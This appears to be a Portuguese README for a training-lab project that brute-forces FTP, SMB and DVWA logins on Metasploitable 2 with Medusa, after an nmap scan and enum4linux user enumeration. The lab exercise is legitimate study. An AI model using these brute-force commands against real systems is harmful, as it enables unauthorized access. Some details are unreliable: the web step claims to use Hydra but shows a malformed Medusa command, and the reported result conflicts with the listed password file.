# Desafio-Medusa-e-Kali-Linux
Documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.
# Testes de Força Bruta no Kali Linux (Medusa e Hydra)

Projeto prático feito para o desafio da DIO usando duas máquinas virtuais no VirtualBox para testar ataques de força bruta em serviços de rede e aplicação web.

## O que tem aqui

- `usuarios.txt` — lista de usuários usada nos testes.
- `senhas.txt` — lista de senhas usada nos testes.
- `/images` — prints dos comandos que rodei no terminal.

---

## Como montei o laboratório

Coloquei o **Kali Linux** e o **Metasploitable 2** no VirtualBox usando rede **Host-Only**.

Antes de começar os ataques, rodei o Nmap para confirmar se as portas que eu ia testar estavam abertas:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.102
```

![Scan Nmap](images/nmap.png)

---

## Listas de usuários e senhas

- `usuarios.txt`: `admin`, `root`, `msfadmin`, `user123`, `teste`
- `senhas.txt`: `admin`,`123456`,`Welcome123`,`msfadmin`,`senha123`

---

## Testes realizados

### 1. Força bruta no FTP (Porta 21)

Com a porta 21 aberta no Metasploitable, rodei o Medusa apontando para o módulo `ftp` usando as duas listas:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -Psenhas.txt -M ftp -t 6
```

Ele achou o usuário `msfadmin` e a senha `msfadmin`. Depois entrei pelo comando `ftp 192.168.56.102` no próprio terminal para confirmar que o login funcionava mesmo.

![Teste FTP](images/medusa_ftp.png)

---

### 2. Enumeração e Password Spraying no SMB (Porta 445)

Aqui a ideia foi primeiro descobrir quais usuários existiam no compartilhamento SMB usando o `enum4linux`:

```bash
enum4linux -U 192.168.56.102 | grep "user:\["
```

Depois usei o Medusa com o módulo `smbnt` testando uma senha só (`-p msfadmin`) contra a lista de usuários:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -p msfadmin -M smbnt
```

Ele confirmou o acesso `msfadmin:msfadmin` no compartilhamento `ADMIN$`.

![Teste SMB](images/medusa_smbnt.png)

---

### 3. Força bruta na tela de login do DVWA (Porta 80)

No teste web, usei o **DVWA** rodando no Metasploitable (`http://192.168.56`).

Como a versão 2.3 do Medusa que veio no meu Kali deu aviso de método inválido (`Invalid method`) para formulários web e acabou dando falso positivo em todas as senhas, adaptei essa etapa usando o **Hydra** direto na página de login (`/dvwa/login.php`):

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^Login=Login' \
-m 'FAIL=Login failed' -t 6
```

O Hydra testou as 25 combinações e encontrou o login `admin` com a senha `password`.

![Teste DVWA](images/medusa_dvwa.png)

---
